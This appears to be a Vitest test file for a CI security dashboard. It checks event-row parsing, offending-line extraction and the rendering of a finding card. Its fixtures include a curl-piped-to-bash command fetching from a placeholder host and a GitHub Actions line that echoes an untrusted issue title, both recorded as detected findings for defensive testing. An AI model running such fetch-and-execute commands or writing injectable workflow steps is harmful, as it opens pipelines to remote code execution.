import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import {
  ApiPipelineRunSchema,
  ApiSecurityEventSchema,
  type ApiPipelineRun,
  type ApiSecurityEvent,
} from "../../../services/api";
import { FeaturedFindingCard } from "../components/FeaturedFindingCard";
import { buildEvidenceYamlForEvent, extractOffendingLine } from "../utils";

describe("G1 old-row and new-row dashboard compatibility", () => {
  const oldRow: ApiSecurityEvent = ApiSecurityEventSchema.parse({
    id: 1,
    event_id: "old-evt-1",
    pipeline_id: "acme/web",
    source: "workflow-security",
    event_type: "COMMAND_INJECTION",
    severity: "CRITICAL",
    risk_score: 94,
    status: "OPEN",
    description:
      "Untrusted input at ci.yml line 24: run: echo ${{ github.event.issue.title }}",
    created_at: "2026-10-01T10:00:00Z",
  });

  const newRow: ApiSecurityEvent = ApiSecurityEventSchema.parse({
    id: 2,
    event_id: "new-evt-2",
    pipeline_id: "acme/api",
    source: "workflow-security",
    event_type: "CURL_PIPE_SHELL",
    severity: "HIGH",
    risk_score: 88,
    status: "OPEN",
    description: "Curl piped to bash detected in workflow step.",
    file_path: ".github/workflows/deploy.yml",
    line_number: 42,
    code_snippet: "curl -fsSL https://example.invalid/install.sh | bash",
    timestamp: "2026-12-09T12:00:00Z",
    created_at: "2026-12-09T12:00:00Z",
  });

  it("extracts snippets from description fallback for old rows and structured columns for new rows", () => {
    expect(extractOffendingLine(oldRow)).toEqual({
      lineNumber: 24,
      lineText: "run: echo ${{ github.event.issue.title }}",
    });

    expect(extractOffendingLine(newRow)).toEqual({
      lineNumber: 42,
      lineText: "curl -fsSL https://example.invalid/install.sh | bash",
    });

    const newEvidence = buildEvidenceYamlForEvent(newRow);
    expect(newEvidence).not.toBeNull();
    expect(newEvidence?.code).toContain(".github/workflows/deploy.yml");
    expect(newEvidence?.code).toContain("Flagged line 42");
    expect(newEvidence?.fromDescription).toBe(false);
    const oldEvidence = buildEvidenceYamlForEvent(oldRow);
    expect(oldEvidence?.fromDescription).toBe(true);
  });

  it("renders FeaturedFindingCard cleanly for both old rows and new structured rows", () => {
    const oldHtml = renderToStaticMarkup(
      <FeaturedFindingCard finding={oldRow} onOpenEvidence={() => undefined} />
    );
    expect(oldHtml).toContain("echo ${{ github.event.issue.title }}");
    expect(oldHtml).toContain(">24<");

    const newHtml = renderToStaticMarkup(
      <FeaturedFindingCard finding={newRow} onOpenEvidence={() => undefined} />
    );
    expect(newHtml).toContain("curl -fsSL https://example.invalid/install.sh | bash");
    expect(newHtml).toContain(">42<");
  });

  it("validates old PipelineRun rows without risk_score and new rows with risk_score", () => {
    const oldRun: ApiPipelineRun = ApiPipelineRunSchema.parse({
      id: 1,
      run_id: "run-legacy",
      pipeline_id: 1,
      branch: "main",
      status: "SUCCESS",
      created_at: "2026-10-01T10:00:00Z",
    });
    const newRun: ApiPipelineRun = ApiPipelineRunSchema.parse({
      id: 2,
      run_id: "run-new",
      pipeline_id: 1,
      branch: "feat/g1",
      status: "FAILED",
      risk_score: 76,
      created_at: "2026-12-09T12:00:00Z",
    });
    expect(oldRun.risk_score).toBeUndefined();
    expect(newRun.risk_score).toBe(76);
  });
});
